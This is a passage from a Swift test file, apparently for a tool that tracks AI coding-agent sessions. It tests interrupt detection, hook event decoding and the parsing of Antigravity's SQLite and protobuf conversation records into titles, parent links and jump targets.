        #expect(!chain.contains(1) && !chain.contains(getpid()))
    }

    @Test func ttyOfAProcess() throws {
        #expect(ProcessUtil.tty(of: -1) == nil)
        #expect(ProcessUtil.tty(of: 1) == nil)  // launchd has no terminal
        // script(1) runs its child on a new pty; the child's tty is what ps reports for it.
        let p = Process()
        p.executableURL = URL(fileURLWithPath: "/usr/bin/script")
        p.arguments = ["-q", "/dev/null", "/bin/sleep", "5"]
        p.standardInput = Pipe()
        p.standardOutput = FileHandle.nullDevice
        try p.run()
        defer { p.terminate() }
        func run(_ tool: String, _ args: [String]) throws -> String {
            let q = Process()
            q.executableURL = URL(fileURLWithPath: tool)
            q.arguments = args
            let out = Pipe()
            q.standardOutput = out
            try q.run()
            q.waitUntilExit()
            return String(decoding: out.fileHandleForReading.readDataToEndOfFile(), as: UTF8.self)
                .trimmingCharacters(in: .whitespacesAndNewlines)
        }
        var child: Int32?
        for _ in 0..<50 where child == nil {
            usleep(50_000)
            child = Int32(try run("/usr/bin/pgrep", ["-P", "\(p.processIdentifier)"]))
        }
        let pid = try #require(child)
        let name = try run("/bin/ps", ["-o", "tty=", "-p", "\(pid)"])
        #expect(name.hasPrefix("ttys"))
        #expect(ProcessUtil.tty(of: pid) == "/dev/" + name)
    }

    @Test func titleSequenceDropsControlCharacters() {
        #expect(TerminalContext.titleSequence("a\u{07}b\u{1b}]c\nd") == "\u{1b}]0;ab]cd\u{07}")
        #expect(TerminalContext(environment: ["TERM_PROGRAM": "Tabby"]).isTabby)
    }

    /// Spooled envelopes from before the field decode unchanged, and `callerSessionId` round-trips.
    @Test func envelopeWithoutAncestorsDecodes() throws {
        let old = HookEnvelope(agent: .codex, event: "Stop", payload: .object([:]))
        var json = try #require(JSONValue.parse(Wire.encode(old)))
        if case .object(var o) = json { o["ancestorPids"] = nil; o["callerSessionId"] = nil; json = .object(o) }
        let back = Wire.decode(HookEnvelope.self, try JSONEncoder().encode(json))
        #expect(back?.ancestorPids == nil && back?.callerSessionId == nil && back?.agent == .codex)

        let tagged = HookEnvelope(agent: .claudeCode, event: "SessionStart", payload: .object([:]),
                                  calledByAgent: true, callerSessionId: "antigravity:conv-42")
        let decoded = Wire.decode(HookEnvelope.self, Wire.encode(tagged))
        #expect(decoded?.calledByAgent == true)
        #expect(decoded?.callerSessionId == "antigravity:conv-42")
    }
}

@Suite struct Interrupts {
    private let prompt = { (text: String, at: TimeInterval) in claude("UserPromptSubmit", ["prompt": .string(text)], at: at) }

    @Test func cursorAndHermesSayItWasTheUser() {
        func kind(_ agent: AgentKind, _ event: String, _ p: [String: JSONValue]) -> AgentEvent.Kind? {
            Normalizer.normalize(HookEnvelope(agent: agent, event: event, receivedAt: t0, payload: .object(p))).last?.kind
        }
        let cur: [String: JSONValue] = ["conversation_id": .string("c"), "hook_event_name": .string("stop")]
        #expect(kind(.cursor, "stop", cur.merging(["status": .string("aborted")]) { $1 }) == .interrupted(lastMessage: nil))
        #expect(kind(.cursor, "stop", cur.merging(["status": .string("completed")]) { $1 }) == .turnEnd(lastMessage: nil))
        let her: [String: JSONValue] = ["session_id": .string("h"), "hook_event_name": .string("on_session_end")]
        #expect(kind(.hermes, "on_session_end", her.merging(["extra": .object(["interrupted": .bool(true)])]) { $1 })
                == .interrupted(lastMessage: nil))
        #expect(kind(.hermes, "on_session_end", her.merging(["extra": .object(["completed": .bool(true)])]) { $1 })
                == .turnEnd(lastMessage: nil))
    }

    @Test func promptIntoARunningTurnCutsItShort() {
        let s = fold([prompt("a", 1), prompt("no, do b", 5)])
        #expect(s.turns.count == 2)
        #expect(s.turns[0].endedAt == t0.addingTimeInterval(5))
        #expect(s.turns[0].interrupted == true)
        #expect(s.turns[1].interrupted == nil && s.status == .running)
    }

    @Test func answeringItsQuestionIsNot() {
        var s = fold([prompt("a", 1)])
        s.status = .needsInput
        s = fold([prompt("the answer", 3)], into: s)
        #expect(s.turns[0].endedAt == t0.addingTimeInterval(3) && s.turns[0].interrupted == nil)
    }

    @Test func stopFailureIsNotTheUser() {
        let s = fold([prompt("a", 1), claude("StopFailure", ["error": .string("overloaded")], at: 2), prompt("again", 9)])
        #expect(s.turns[0].endedAt == t0.addingTimeInterval(2) && s.turns[0].interrupted == nil)
    }

    @Test func markerJustAfterARetypeIsTheSameEsc() {
        // Esc at 4, typed again at 5 (ending turn 1); the marker is written at 5.2.
        var s = fold([prompt("a", 1), prompt("b", 5)])
        s = SessionReducer.apply(AgentEvent(agent: .claudeCode, sessionId: "s1", at: t0.addingTimeInterval(6),
                                            kind: .interruptSeen(at: t0.addingTimeInterval(5.2))), to: s)
        #expect(s.turns.map(\.interrupted) == [true, nil])
    }

    @Test func lateInterruptHookLeavesTheNextTurn() {
        var s = fold([prompt("a", 1), prompt("b", 5)])
        s = SessionReducer.apply(AgentEvent(agent: .claudeCode, sessionId: "s1", at: t0.addingTimeInterval(4),
                                            kind: .interrupted(lastMessage: nil)), to: s)
        #expect(s.turns[1].interrupted == nil && s.status == .running)
    }

    @Test func promptAfterAFinishedTurnIsNot() {
        let s = fold([prompt("a", 1), claude("Stop", at: 3), prompt("b", 5)])
        #expect(s.turns[0].interrupted == nil && s.turns[0].endedAt == t0.addingTimeInterval(3))
    }

    @Test func backgroundReportIsNotTheUser() {
        var s = fold([prompt("a", 1)])
        s.backgroundTasks = ["t1"]
        s = fold([prompt("<task-notification><task-id>t1</task-id></task-notification>", 4)], into: s)
        #expect(s.turns[0].interrupted == nil && s.turns[0].endedAt == nil)
    }

    @Test func hookInterruptEndsAndMarksQuietly() {
        let running = fold([prompt("a", 1)])
        let e = AgentEvent(agent: .claudeCode, sessionId: "s1", at: t0.addingTimeInterval(4), kind: .interrupted(lastMessage: nil))
        let s = SessionReducer.apply(e, to: running)
        #expect(s.status == .idle && s.turns[0].interrupted == true)
        #expect(Alerts.between(running, s) == nil)
        // An interrupt after the turn already ended marks nothing.
        let done = fold([prompt("a", 1), claude("Stop", at: 2)])
        #expect(SessionReducer.apply(e, to: done).turns[0].interrupted == nil)
    }

    @Test func transcriptMarksTheTurnRunningThen() {
        // Esc ended turn 1 (the session file went idle), then turn 2 ran and finished.
        var s = fold([prompt("a", 1), claude("Stop", at: 3), prompt("b", 10), claude("Stop", at: 12)])
        s = SessionReducer.apply(AgentEvent(agent: .claudeCode, sessionId: "s1", at: t0.addingTimeInterval(20),
                                            kind: .interruptSeen(at: t0.addingTimeInterval(2.5))), to: s)
        #expect(s.turns.map(\.interrupted) == [true, nil])
        #expect(s.status == .idle && s.lastEventAt == t0.addingTimeInterval(12))
    }

    @Test func transcriptMarkerEndsTheTurnEscLeftOpen() {
        // Esc 0.1 s after the last tool ended: no Stop, and the idle session file is too close to trust.
        let running = fold([prompt("a", 1),
                            claude("PreToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u1"),
                                                  "tool_input": .object(["command": .string("ls")])], at: 2),
                            claude("PostToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u1")], at: 3)])
        let idle = SessionReducer.apply(AgentEvent(agent: .claudeCode, sessionId: "s1", at: t0.addingTimeInterval(3.1),
                                                   kind: .statusSnapshot(.idle)), to: running)
        #expect(idle.status == .running)
        let s = SessionReducer.apply(AgentEvent(agent: .claudeCode, sessionId: "s1", at: t0.addingTimeInterval(20),
                                                kind: .interruptSeen(at: t0.addingTimeInterval(3.2))), to: idle)
        #expect(s.status == .idle && s.turns[0].interrupted == true)
        #expect(s.turns[0].endedAt == t0.addingTimeInterval(3.2) && s.lastEventAt == t0.addingTimeInterval(3))
        #expect(Alerts.between(running, s) == nil)
        // The agent went on after the marker: it was not the end.
        let after = fold([claude("PreToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u2"),
                                                "tool_input": .object(["command": .string("pwd")])], at: 4)], into: running)
        let kept = SessionReducer.apply(AgentEvent(agent: .claudeCode, sessionId: "s1", at: t0.addingTimeInterval(20),
                                                   kind: .interruptSeen(at: t0.addingTimeInterval(3.2))), to: after)
        #expect(kept.status == .running && kept.turns[0].endedAt == nil)
    }

    /// Esc on a permission prompt, then a new prompt at once: the marker, stamped just after,
    /// is the old turn's, though no flag marked that one.
    @Test func markerJustAfterAPromptTypedOnAQuestionIsTheTurnBefores() {
        let asked = fold([prompt("a", 1),
                          claude("PermissionRequest", ["tool_name": .string("Bash"), "tool_input": .object(["command": .string("rm x")])], at: 2),
                          prompt("b", 5)])
        #expect(asked.turns.count == 2 && asked.turns[0].interrupted == nil)
        let s = SessionReducer.apply(AgentEvent(agent: .claudeCode, sessionId: "s1", at: t0.addingTimeInterval(9),
                                                kind: .interruptSeen(at: t0.addingTimeInterval(5.3))), to: asked)
        #expect(s.status == .running && s.turns[1].endedAt == nil && s.turns[1].interrupted == nil)
    }
}

@Suite struct AntigravityJumpTests {
    @Test func conversationLinkURLMatching() {
        let id = "7cbd051c-98ad-4df3-9a27-e54d3c835784"
        #expect(SessionState.matchesAntigravityURL("http://127.0.0.1:54321/c/\(id)", conversationId: id))
        #expect(SessionState.matchesAntigravityURL("https://127.0.0.1:54321/c/\(id)?focused=1", conversationId: id))
        #expect(SessionState.matchesAntigravityURL("/c/\(id)", conversationId: id))
        #expect(SessionState.matchesAntigravityURL("http://127.0.0.1:54321/#/c/\(id)", conversationId: id))
        #expect(SessionState.matchesAntigravityURL("http://127.0.0.1:54321/app/c/\(id)", conversationId: id))
        #expect(SessionState.antigravityConversationId(fromURL: "http://127.0.0.1:54321/c/\(id)") == id)
        #expect(SessionState.antigravityConversationId(fromURL: "https://example.com/docs") == nil)
        #expect(!SessionState.matchesAntigravityURL("http://127.0.0.1:54321/c/\(id)/extra", conversationId: id))
        #expect(!SessionState.matchesAntigravityURL("http://127.0.0.1:54321/c/other-id", conversationId: id))
        #expect(!SessionState.matchesAntigravityURL("conversation://\(id)", conversationId: id))
        #expect(!SessionState.matchesAntigravityURL("http://127.0.0.1:54321/c/\(id)", conversationId: ""))
        #expect(!SessionState.matchesAntigravityURL("http://127.0.0.1:54321/c/\(id)", conversationId: "a/b"))
    }

    @Test func antigravityIndexTitlesAndParentLinks() throws {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("yaak-ag-idx-\(UUID().uuidString)")
        let agDir = dir.appendingPathComponent(".gemini/antigravity")
        try FileManager.default.createDirectory(at: agDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }

        let dbURL = agDir.appendingPathComponent("conversation_summaries.db")
        var db: OpaquePointer?
        #expect(sqlite3_open(dbURL.path, &db) == SQLITE_OK)
        let setup = """
            PRAGMA journal_mode=WAL;
            CREATE TABLE conversation_summaries (
                conversation_id TEXT PRIMARY KEY,
                title TEXT NOT NULL DEFAULT '',
                parent_conversation_id TEXT NOT NULL DEFAULT '',
                status TEXT NOT NULL DEFAULT '',
                not_fully_idle INTEGER NOT NULL DEFAULT 0,
                killed INTEGER NOT NULL DEFAULT 0
            );
            INSERT INTO conversation_summaries VALUES ('root-1', 'Apple Golf Card Polish', '', 'CASCADE_RUN_STATUS_IDLE', 1, 0);
            INSERT INTO conversation_summaries VALUES ('done-1', 'Finished Task', '', 'CASCADE_RUN_STATUS_IDLE', 0, 0);
            INSERT INTO conversation_summaries VALUES ('killed-1', 'Killed Task', '', 'CASCADE_RUN_STATUS_IDLE', 1, 1);
            INSERT INTO conversation_summaries VALUES ('sub-1', '', 'root-1', 'CASCADE_RUN_STATUS_RUNNING', 1, 0);
            INSERT INTO conversation_summaries VALUES ('sub-2', '', 'sub-1', 'CASCADE_RUN_STATUS_IDLE', 0, 0);
            INSERT INTO conversation_summaries VALUES ('cyc-a', 'A', 'cyc-b', 'CASCADE_RUN_STATUS_IDLE', 0, 0);
            INSERT INTO conversation_summaries VALUES ('cyc-b', 'B', 'cyc-a', 'CASCADE_RUN_STATUS_IDLE', 0, 0);
            """
        #expect(sqlite3_exec(db, setup, nil, nil, nil) == SQLITE_OK)
        sqlite3_close(db)

        let index = AntigravityIndex()
        var rootSession = SessionState(agent: .antigravity, sessionId: "root-1", at: Date())
        rootSession.transcriptPath = agDir.appendingPathComponent("brain/root-1/.system_generated/logs/transcript.jsonl").path
        var subSession = SessionState(agent: .antigravity, sessionId: "sub-2", at: Date())
        subSession.transcriptPath = agDir.appendingPathComponent("brain/sub-2/.system_generated/logs/transcript.jsonl").path

        #expect(AntigravityIndex.dbURL(for: rootSession, home: dir) == dbURL)
        #expect(index.title(for: rootSession, home: dir) == "Apple Golf Card Polish")
        #expect(index.summary(for: rootSession, home: dir)?.isBackgroundWorking == true)
        #expect(index.lookup(conversationId: "done-1", in: dbURL)?.isBackgroundWorking == false)
        #expect(index.lookup(conversationId: "killed-1", in: dbURL)?.isBackgroundWorking == false)
        #expect(index.rootParentId(for: rootSession, home: dir) == nil)
        #expect(index.title(for: subSession, home: dir) == nil)
        #expect(index.rootParentId(for: subSession, home: dir) == "root-1")
        // Cycle safety: terminates cleanly.
        #expect(index.rootParentId(of: "cyc-a", in: dbURL) != nil)

        // Flavor routing for CLI and IDE transcripts.
        var cliSession = SessionState(agent: .antigravity, sessionId: "c1", at: Date())
        cliSession.transcriptPath = dir.appendingPathComponent(".gemini/antigravity-cli/brain/c1/transcript.jsonl").path
        #expect(AntigravityIndex.dbURL(for: cliSession, home: dir).path.hasSuffix("/.gemini/antigravity-cli/conversation_summaries.db"))

        // WAL update invalidates cache and surfaces renamed title + cleared not_fully_idle.
        var db2: OpaquePointer?
        #expect(sqlite3_open(dbURL.path, &db2) == SQLITE_OK)
        usleep(10_000)
        #expect(sqlite3_exec(db2, "UPDATE conversation_summaries SET title = 'Renamed Title', not_fully_idle = 0 WHERE conversation_id = 'root-1';", nil, nil, nil) == SQLITE_OK)
        // Touch WAL mtime to guarantee distinct filesystem timestamp on coarse filesystems.
        let future = Date().addingTimeInterval(2)
        try? FileManager.default.setAttributes([.modificationDate: future], ofItemAtPath: dbURL.path + "-wal")
        try? FileManager.default.setAttributes([.modificationDate: future], ofItemAtPath: dbURL.path)
        #expect(index.title(for: rootSession, home: dir) == "Renamed Title")
        #expect(index.summary(for: rootSession, home: dir)?.isBackgroundWorking == false)
        sqlite3_close(db2)
    }

    @Test func antigravityBackgroundTaskHoldsStopUntilFullyIdle() {
        let base = Date(timeIntervalSince1970: 2_000_000)
        func ag(_ event: String, _ extra: [String: JSONValue] = [:], at offset: TimeInterval) -> HookEnvelope {
            var obj: [String: JSONValue] = ["conversationId": .string("bg-1"), "cwd": .string("/tmp/LY-Analysis")]
            obj.merge(extra) { $1 }
            return HookEnvelope(agent: .antigravity, event: event, receivedAt: base.addingTimeInterval(offset),
                                agentPid: 5094, payload: .object(obj))
        }
        var s = SessionState(agent: .antigravity, sessionId: "bg-1", at: base)
        for env in [
            ag("PreInvocation", ["lastUserInput": .string("Run CUDA ablation")], at: 1),
            ag("PreToolUse", ["toolCall": .object(["id": .string("t1"), "name": .string("run_command"),
                                                   "args": .object(["CommandLine": .string("ssh colab train.py")])])], at: 2),
            ag("PostToolUse", ["toolCall": .object(["id": .string("t1"), "name": .string("run_command")])], at: 3),
        ] {
            for ev in Normalizer.normalize(env) { s = SessionReducer.apply(ev, to: s) }
        }
        // Background command is still running (`not_fully_idle = 1`): hold before applying Stop.
        let beforeStop = s
        s = SessionReducer.apply(AgentEvent(agent: .antigravity, sessionId: "bg-1", at: base.addingTimeInterval(4),
                                            kind: .backgroundStart(id: AntigravityIndex.backgroundTaskId)), to: s)
        for ev in Normalizer.normalize(ag("Stop", at: 4)) { s = SessionReducer.apply(ev, to: s) }
        #expect(s.status == .running)
        #expect(s.display == .running)
        #expect(s.unreadSince == nil)
        #expect(s.turns.last?.endedAt == base.addingTimeInterval(4))
        #expect(Alerts.between(beforeStop, s) == nil)

        // Quiet for 15 minutes while language_server (pid 5094) is still alive: not stuck.
        let check = StuckDetector.evaluate(s, now: base.addingTimeInterval(904), config: StuckConfig(), isAlive: { $0 == 5094 })
        #expect(check == nil)

        // Once `not_fully_idle` clears to 0, backgroundEnd settles the held turn cleanly to review + done alert.
        let settled = SessionReducer.apply(AgentEvent(agent: .antigravity, sessionId: "bg-1", at: base.addingTimeInterval(4),
                                                      kind: .backgroundEnd(id: AntigravityIndex.backgroundTaskId)), to: s)
        #expect(settled.status == .idle)
        #expect(settled.display == .review)
        #expect(settled.unreadSince == base.addingTimeInterval(4))
        #expect(Alerts.between(s, settled) == .done(nil))
    }

    @Test func antigravityRawSummaryLinksWorkflowWorkersAndSubagentRoles() throws {
        func pbVarint(_ v: UInt64) -> Data {
            var x = v
            var out = Data()
            repeat {
                var byte = UInt8(x & 0x7F)
                x >>= 7
                if x != 0 { byte |= 0x80 }
                out.append(byte)
            } while x != 0
            return out
        }
        func pbBytes(_ field: UInt64, _ payload: Data) -> Data {
            pbVarint((field << 3) | 2) + pbVarint(UInt64(payload.count)) + payload
        }
        func pbString(_ field: UInt64, _ s: String) -> Data { pbBytes(field, Data(s.utf8)) }
        func pbInt(_ field: UInt64, _ v: UInt64) -> Data { pbVarint((field << 3) | 0) + pbVarint(v) }

        // Top-level conversation whose trajectory_metadata.root_conversation_id equals its own id.
        let rootRaw = pbString(1, "Golf Club Usability And Training Analysis")
            + pbBytes(17, pbString(6, "root-wf"))

        // run_workflow worker: SQLite parent_conversation_id is empty, while raw_summary carries
        // trajectory_metadata.root_conversation_id (f6) and source_metadata.tool (f12.f1).
        let toolSource = pbString(1, "root-wf") + pbInt(2, 361) + pbString(4, "B3 Roboflow BoxPrompt Prep")
        let sourceMeta = pbBytes(1, toolSource) + pbInt(3, 1)
        let workerRaw = pbString(1, "Task ID: B3 — Build Box-Prompted SAM3 script")
            + pbBytes(17, pbString(6, "root-wf") + pbBytes(12, sourceMeta))

        // invoke_subagent child: SQLite parent_conversation_id set, role in subagent_spec (f17.f8.f2).
        let subSpec = pbString(1, "self") + pbString(2, "iOS Club Runtime Engineer")
        let subRaw = pbBytes(17, pbString(5, "root-wf") + pbString(6, "root-wf") + pbBytes(8, subSpec))

        // Root-only child (no source_metadata, no SQLite parent_conversation_id, non-self root_conversation_id).
        let rootOnlyRaw = pbBytes(17, pbString(6, "root-wf") + pbBytes(8, pbString(1, "research")))

        // Malformed / truncated protobuf blob must fail safely without crashing.
        let brokenRaw = Data([0x8A, 0x01, 0xFF, 0xFF, 0x01])

        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("yaak-ag-wf-\(UUID().uuidString)")
        let agDir = dir.appendingPathComponent(".gemini/antigravity")
        try FileManager.default.createDirectory(at: agDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }

        let dbURL = agDir.appendingPathComponent("conversation_summaries.db")
        var db: OpaquePointer?
        #expect(sqlite3_open(dbURL.path, &db) == SQLITE_OK)
        let ddl = """
            CREATE TABLE conversation_summaries (
                conversation_id TEXT PRIMARY KEY,
                title TEXT NOT NULL DEFAULT '',
                parent_conversation_id TEXT NOT NULL DEFAULT '',
                status TEXT NOT NULL DEFAULT '',
                not_fully_idle INTEGER NOT NULL DEFAULT 0,
                killed INTEGER NOT NULL DEFAULT 0,
                raw_summary BLOB
            );
            """
        #expect(sqlite3_exec(db, ddl, nil, nil, nil) == SQLITE_OK)

        func insert(_ id: String, title: String, parent: String, raw: Data) {
            var stmt: OpaquePointer?
            let sql = "INSERT INTO conversation_summaries VALUES (?, ?, ?, 'CASCADE_RUN_STATUS_RUNNING', 1, 0, ?);"
            #expect(sqlite3_prepare_v2(db, sql, -1, &stmt, nil) == SQLITE_OK)
            let transient = unsafeBitCast(-1, to: sqlite3_destructor_type.self)
            sqlite3_bind_text(stmt, 1, id, -1, transient)
            sqlite3_bind_text(stmt, 2, title, -1, transient)
            sqlite3_bind_text(stmt, 3, parent, -1, transient)
            _ = raw.withUnsafeBytes { buf in
                sqlite3_bind_blob(stmt, 4, buf.baseAddress, Int32(buf.count), transient)
            }
            #expect(sqlite3_step(stmt) == SQLITE_DONE)
            sqlite3_finalize(stmt)
        }

        insert("root-wf", title: "Golf Club Usability And Training Analysis", parent: "", raw: rootRaw)
        insert("wf-b3", title: "", parent: "", raw: workerRaw)
        insert("sub-ios", title: "", parent: "root-wf", raw: subRaw)
        insert("sub-res", title: "", parent: "", raw: rootOnlyRaw)
        insert("broken", title: "Still Readable", parent: "", raw: brokenRaw)
        sqlite3_close(db)

        let index = AntigravityIndex()
        // Top-level conversation with self-referential root_conversation_id stays top-level.
        #expect(index.rootParentId(of: "root-wf", in: dbURL) == nil)
        #expect(index.lookup(conversationId: "root-wf", in: dbURL)?.title == "Golf Club Usability And Training Analysis")

        // run_workflow worker folds under root-wf and picks up its concise tool title.
        #expect(index.rootParentId(of: "wf-b3", in: dbURL) == "root-wf")
        #expect(index.lookup(conversationId: "wf-b3", in: dbURL)?.title == "B3 Roboflow BoxPrompt Prep")

        // invoke_subagent child keeps parent link and picks up its subagent_spec role.
        #expect(index.rootParentId(of: "sub-ios", in: dbURL) == "root-wf")
        #expect(index.lookup(conversationId: "sub-ios", in: dbURL)?.title == "iOS Club Runtime Engineer")

        // Non-self root_conversation_id links even without source_metadata; non-"self" type becomes fallback title.
        #expect(index.rootParentId(of: "sub-res", in: dbURL) == "root-wf")
        #expect(index.lookup(conversationId: "sub-res", in: dbURL)?.title == "research")

        // Truncated raw_summary does not crash or corrupt SQLite columns.
        #expect(index.rootParentId(of: "broken", in: dbURL) == nil)
        #expect(index.lookup(conversationId: "broken", in: dbURL)?.title == "Still Readable")
    }

    @Test func antigravitySideQuestionsResolveTitlesAndJumpTargets() throws {
        func pbVarint(_ v: UInt64) -> Data {
            var x = v
            var out = Data()
            repeat {
                var byte = UInt8(x & 0x7F)
                x >>= 7
                if x != 0 { byte |= 0x80 }
                out.append(byte)
            } while x != 0
            return out
        }
        func pbBytes(_ field: UInt64, _ payload: Data) -> Data {
            pbVarint((field << 3) | 2) + pbVarint(UInt64(payload.count)) + payload
        }
        func pbString(_ field: UInt64, _ s: String) -> Data { pbBytes(field, Data(s.utf8)) }
        func pbMapEntry(_ field: UInt64, key: String, value: String) -> Data {
            pbBytes(field, pbString(1, key) + pbString(2, value))
        }

        // Parent conversation annotations (field 15):
        // - f17: side_question_cascade_ids
        // - f18: side_question_titles (map<string, string>)
        let annotations = pbString(1, "有机CMF设计")
            + pbString(17, "btw-titled")
            + pbString(17, "btw-untitled")
            + pbString(17, "btw-ann-only")
            + pbString(17, "btw-promoted")
            + pbMapEntry(18, key: "btw-titled", value: "B5 Color Expansion And Posters")
            + pbMapEntry(18, key: "btw-ann-only", value: "Annotation Only Side Question")
            + pbMapEntry(18, key: "btw-promoted", value: "Old Side Question Title")
        let hostRaw = pbString(1, "有机CMF设计") + pbBytes(15, annotations) + pbBytes(17, pbString(6, "host-1"))
        let subSpec = pbString(1, "image-generator") + pbString(2, "B5 Colorway 01 Oatmeal Sand")
        let subOfBtwRaw = pbBytes(17, pbString(5, "btw-titled") + pbString(6, "btw-titled") + pbBytes(8, subSpec))

        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("yaak-ag-btw-\(UUID().uuidString)")
        let agDir = dir.appendingPathComponent(".gemini/antigravity")
        try FileManager.default.createDirectory(at: agDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }

        let dbURL = agDir.appendingPathComponent("conversation_summaries.db")
        var db: OpaquePointer?
        #expect(sqlite3_open(dbURL.path, &db) == SQLITE_OK)
        let ddl = """
            CREATE TABLE conversation_summaries (
                conversation_id TEXT PRIMARY KEY,
                title TEXT NOT NULL DEFAULT '',
                parent_conversation_id TEXT NOT NULL DEFAULT '',
                status TEXT NOT NULL DEFAULT '',
                not_fully_idle INTEGER NOT NULL DEFAULT 0,
                killed INTEGER NOT NULL DEFAULT 0,
                raw_summary BLOB
            );
            CREATE TABLE conversation_parents (
                conversation_id TEXT PRIMARY KEY,
                parent_id TEXT NOT NULL
            ) WITHOUT ROWID;
            INSERT INTO conversation_parents VALUES ('btw-titled', 'host-1');
            INSERT INTO conversation_parents VALUES ('btw-untitled', 'host-1');
            INSERT INTO conversation_parents VALUES ('cyc-sq-a', 'cyc-sq-b');
            INSERT INTO conversation_parents VALUES ('cyc-sq-b', 'cyc-sq-a');
            """
        #expect(sqlite3_exec(db, ddl, nil, nil, nil) == SQLITE_OK)

        func insert(_ id: String, title: String, parent: String, raw: Data) {
            var stmt: OpaquePointer?
            let sql = "INSERT INTO conversation_summaries VALUES (?, ?, ?, 'CASCADE_RUN_STATUS_IDLE', 0, 0, ?);"
            #expect(sqlite3_prepare_v2(db, sql, -1, &stmt, nil) == SQLITE_OK)
            let transient = unsafeBitCast(-1, to: sqlite3_destructor_type.self)
            sqlite3_bind_text(stmt, 1, id, -1, transient)
            sqlite3_bind_text(stmt, 2, title, -1, transient)
            sqlite3_bind_text(stmt, 3, parent, -1, transient)
            _ = raw.withUnsafeBytes { buf in
                sqlite3_bind_blob(stmt, 4, buf.baseAddress, Int32(buf.count), transient)
            }
            #expect(sqlite3_step(stmt) == SQLITE_DONE)
            sqlite3_finalize(stmt)
        }

        insert("host-1", title: "有机CMF设计", parent: "", raw: hostRaw)
        insert("sub-of-btw", title: "", parent: "btw-titled", raw: subOfBtwRaw)
        // Promoted `/btw`: has its own top-level conversation_summaries row and no conversation_parents entry.
        insert("btw-promoted", title: "Promoted Standalone Title", parent: "", raw: Data())
        sqlite3_close(db)

        let index = AntigravityIndex()

        // Titled `/btw`: stays standalone (`rootParentId == nil`), gets real title, jumps to host + tab.
        #expect(index.rootParentId(of: "btw-titled", in: dbURL) == nil)
        let btwSummary = index.lookup(conversationId: "btw-titled", in: dbURL)
        #expect(btwSummary?.isSideQuestion == true)
        #expect(btwSummary?.sideQuestionParentId == "host-1")
        #expect(btwSummary?.title == "B5 Color Expansion And Posters")
        #expect(index.jumpTarget(of: "btw-titled", in: dbURL) == AntigravityJumpTarget(
            conversationId: "host-1",
            conversationTitle: "有机CMF设计",
            sideQuestionTitle: "B5 Color Expansion And Posters"
        ))

        // Untitled `/btw` (brand new before title generation): still jumps to its host conversation.
        #expect(index.rootParentId(of: "btw-untitled", in: dbURL) == nil)
        #expect(index.lookup(conversationId: "btw-untitled", in: dbURL)?.title == nil)
        #expect(index.jumpTarget(of: "btw-untitled", in: dbURL) == AntigravityJumpTarget(
            conversationId: "host-1",
            conversationTitle: "有机CMF设计",
            sideQuestionTitle: nil
        ))

        // Annotation-only `/btw` (not in `conversation_parents` yet): still resolves title and host.
        #expect(index.rootParentId(of: "btw-ann-only", in: dbURL) == nil)
        #expect(index.jumpTarget(of: "btw-ann-only", in: dbURL) == AntigravityJumpTarget(
            conversationId: "host-1",
            conversationTitle: "有机CMF设计",
            sideQuestionTitle: "Annotation Only Side Question"
        ))

        // Subagent spawned by a `/btw` conversation folds under the `/btw` card, while jumping resolves
        // all the way to the host sidebar conversation and the `/btw` tab.
        #expect(index.rootParentId(of: "sub-of-btw", in: dbURL) == "btw-titled")
        #expect(index.lookup(conversationId: "sub-of-btw", in: dbURL)?.title == "B5 Colorway 01 Oatmeal Sand")
        #expect(index.jumpTarget(of: "sub-of-btw", in: dbURL) == AntigravityJumpTarget(
            conversationId: "host-1",
            conversationTitle: "有机CMF设计",
            sideQuestionTitle: "B5 Color Expansion And Posters"
        ))

        // Promoted `/btw` is now a normal top-level conversation and jumps directly to itself.
        #expect(index.lookup(conversationId: "btw-promoted", in: dbURL)?.isSideQuestion == false)
        #expect(index.jumpTarget(of: "btw-promoted", in: dbURL) == AntigravityJumpTarget(
            conversationId: "btw-promoted",
            conversationTitle: "Promoted Standalone Title",
            sideQuestionTitle: nil
        ))

        // Host itself jumps directly without touching side-question tabs.
        #expect(index.jumpTarget(of: "host-1", in: dbURL) == AntigravityJumpTarget(
            conversationId: "host-1",
            conversationTitle: "有机CMF设计",
            sideQuestionTitle: nil
        ))

        // Cycle safety on `conversation_parents`.
        let cyc = index.jumpTarget(of: "cyc-sq-a", in: dbURL)
        #expect(cyc.conversationId == "cyc-sq-b" || cyc.conversationId == "cyc-sq-a")
    }

    @Test func antigravityRootParentLookupByRawConversationIdChecksFlavorDBs() throws {
        let tmp = FileManager.default.temporaryDirectory.appendingPathComponent("yaak-ag-flavors-\(UUID().uuidString)")
        let cliDir = tmp.appendingPathComponent(".gemini/antigravity-cli")
        try FileManager.default.createDirectory(at: cliDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tmp) }
        let dbURL = cliDir.appendingPathComponent("conversation_summaries.db")
        var db: OpaquePointer?
        #expect(sqlite3_open(dbURL.path, &db) == SQLITE_OK)
        let sql = """
            CREATE TABLE conversation_summaries (conversation_id TEXT PRIMARY KEY, title TEXT, parent_conversation_id TEXT);
            INSERT INTO conversation_summaries VALUES ('cli-root', 'Root', '');
            INSERT INTO conversation_summaries VALUES ('cli-sub', '', 'cli-root');
            """
        #expect(sqlite3_exec(db, sql, nil, nil, nil) == SQLITE_OK)
        sqlite3_close(db)

        let index = AntigravityIndex()
        #expect(index.rootParentId(ofConversationId: "cli-sub", home: tmp) == "cli-root")
        #expect(index.rootParentId(ofConversationId: "cli-root", home: tmp) == nil)
        #expect(index.rootParentId(ofConversationId: "unknown", home: tmp) == nil)
    }

    @Test func antigravityIndexParsesLastModifiedTimestamps() throws {
        let tmp = FileManager.default.temporaryDirectory.appendingPathComponent("yaak-ag-time-\(UUID().uuidString)")
        let agDir = tmp.appendingPathComponent(".gemini/antigravity")
        try FileManager.default.createDirectory(at: agDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tmp) }

        let dbURL = agDir.appendingPathComponent("conversation_summaries.db")
        var db: OpaquePointer?
        #expect(sqlite3_open(dbURL.path, &db) == SQLITE_OK)
        let sql = """
            CREATE TABLE conversation_summaries (
